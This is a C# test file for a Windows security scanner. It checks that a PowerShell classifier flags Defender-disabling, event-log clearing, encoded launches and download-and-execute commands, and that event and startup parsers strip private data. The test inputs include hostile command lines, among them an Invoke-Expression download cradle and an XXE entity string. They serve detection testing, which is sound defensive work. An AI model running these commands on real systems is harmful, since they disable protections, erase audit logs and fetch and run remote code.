using Fosheptic.Scanner;

namespace Fosheptic.Tests;

public sealed class Scanner06ProjectionTests
{
    [Theory]
    [InlineData("Set-MpPreference -DisableRealtimeMonitoring $true", "protection-disable")]
    [InlineData("Set-MpPreference -DisableIOAVProtection:$true", "protection-disable")]
    [InlineData("wevtutil.exe cl System", "eventlog-clear")]
    [InlineData("Clear-EventLog -LogName 'Application'", "eventlog-clear")]
    [InlineData("powershell.exe -NoProfile -EncodedCommand 'c2VjcmV0'", "encoded-launch")]
    [InlineData("pwsh -enc c2VjcmV0", "encoded-launch")]
    [InlineData("Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/private?token=secret')", "download-execute")]
    [InlineData("$x=Invoke-WebRequest 'https://example.invalid'; iex $x.Content", "download-execute")]
    public void LocalClassifierEmitsOnlyExpectedSignal(string command, string expected)
    {
        Assert.Equal([expected], PowerShellSignalClassifier.Classify(command));
        Assert.All(PowerShellSignalClassifier.Classify(command), signal => Assert.DoesNotContain("secret", signal));
    }

    [Theory]
    [InlineData("Get-Process | Select-Object Name")]
    [InlineData("Write-Output 'Set-MpPreference -DisableRealtimeMonitoring $true'")]
    [InlineData("# wevtutil cl System\nGet-Date")]
    [InlineData("<# Invoke-Expression (New-Object Net.WebClient).DownloadString('x') #>\nGet-Date")]
    [InlineData("Set-MpPreference -DisableRealtimeMonitoring $false")]
    [InlineData("Set-MpPreference -DisableRealtimeMonitoring:$false")]
    [InlineData("Write-Output Set-MpPreference -DisableRealtimeMonitoring $true")]
    [InlineData("Write-Output powershell -EncodedCommand abc")]
    [InlineData("Invoke-WebRequest 'https://example.invalid' -OutFile package.zip")]
    [InlineData("Get-Help Set-MpPreference -Full")]
    [InlineData("$x=@'\nwevtutil cl System\n'@\nWrite-Output $x")]
    public void QuotesCommentsNormalCommandsAndProtectionEnablingAreNotSignals(string command) =>
        Assert.Empty(PowerShellSignalClassifier.Classify(command));

    [Fact]
    public void ClassifierRejectsOversizedInputAndDoesNotReturnRawArguments()
    {
        Assert.Empty(PowerShellSignalClassifier.Classify(new string('x',PowerShellSignalClassifier.MaxCharacters+1)));
        var result=PowerShellSignalClassifier.Classify("powershell -EncodedCommand 'PRIVATE-CREDENTIAL'; wevtutil cl System");
        Assert.Equal(new[] {"encoded-launch","eventlog-clear"},result);
        Assert.DoesNotContain(result,item=>item.Contains("PRIVATE",StringComparison.Ordinal));
    }

    [Fact]
    public void CrashProjectionConstrainsProviderAndDiscardsPathsAndUnrelatedFields()
    {
        const string xml="""
        <Event><EventData>
        <Data Name="AppName">C:\Users\private\Example.exe</Data>
        <Data Name="ModuleName">C:\Users\private\module.dll</Data>
        <Data Name="ExceptionCode">0xc0000005</Data>
        <Data Name="AppPath">C:\Users\private\Example.exe</Data>
        <Data Name="Secret">PRIVATE-TOKEN</Data>
        </EventData></Event>
        """;
        var result=WindowsEventProjection.CrashFields("Application Error",1000,xml);
        Assert.Equal(new WindowsEventProjection.Crash("Example.exe","module.dll","C0000005"),result);
        Assert.Null(WindowsEventProjection.CrashFields("Other Provider",1000,xml));
        Assert.Null(WindowsEventProjection.CrashFields("Microsoft-Windows-WER-SystemErrorReporting",1001,xml));
        Assert.DoesNotContain("private",result!.ToString(),StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("TOKEN",result.ToString(),StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void WerProjectionRequiresKnownCrashSignatureAndNeverReadsRawReportText()
    {
        const string xml="""
        <Event><EventData><Data Name="EventName">APPCRASH</Data>
        <Data Name="P1">Example.exe</Data><Data Name="P4">module.dll</Data>
        <Data Name="P7">c0000374</Data><Data Name="ReportText">PRIVATE</Data>
        </EventData></Event>
        """;
        Assert.Equal(new WindowsEventProjection.Crash("Example.exe","module.dll","C0000374"),
            WindowsEventProjection.CrashFields("Windows Error Reporting",1001,xml));
        Assert.Null(WindowsEventProjection.CrashFields("Windows Error Reporting",1001,xml.Replace("APPCRASH","WinSetupDiag02")));
        Assert.Null(WindowsEventProjection.CrashFields("Windows Error Reporting",1001,"<!DOCTYPE x [<!ENTITY e SYSTEM 'file:///private'>]><Event><EventData>&e;</EventData></Event>"));
        Assert.Null(WindowsEventProjection.Data(new string('x',WindowsEventProjection.MaxXmlCharacters+1)));
    }

    [Theory]
    [InlineData(0u,"trusted-offline")]
    [InlineData(0x800B0100u,"unsigned")]
    [InlineData(0x80096010u,"digest-mismatch")]
    [InlineData(0x800B0109u,"untrusted-offline")]
    [InlineData(0x800B0001u,"unavailable")]
    public void BadDigestIsNotCollapsedIntoGenericTrustFailure(uint status,string expected) => Assert.Equal(expected,FileTrust.Status(status));

    [Fact]
    public void StartupProjectionOmitsArgumentsAndDoesNotResolveRemoteOrAmbiguousTargets()
    {
        var quoted=StartupProjection06.Resolve("\"C:\\Program Files\\Example\\tool.exe\" --token=PRIVATE");
        Assert.Equal("tool.exe",quoted?.Name);
        Assert.DoesNotContain("PRIVATE",quoted!.ToString());
        Assert.Null(StartupProjection06.Resolve("C:\\Program Files\\Example\\tool.exe --token=PRIVATE"));
        var remote=StartupProjection06.Resolve("\\\\remote\\share\\tool.exe",true);
        Assert.Equal("tool.exe",remote?.Name);
        Assert.Null(remote?.LocalPath);
        Assert.Null(remote?.LocationClass);
        Assert.Null(StartupProjection06.Resolve("tool.exe\n--bad"));
    }
}
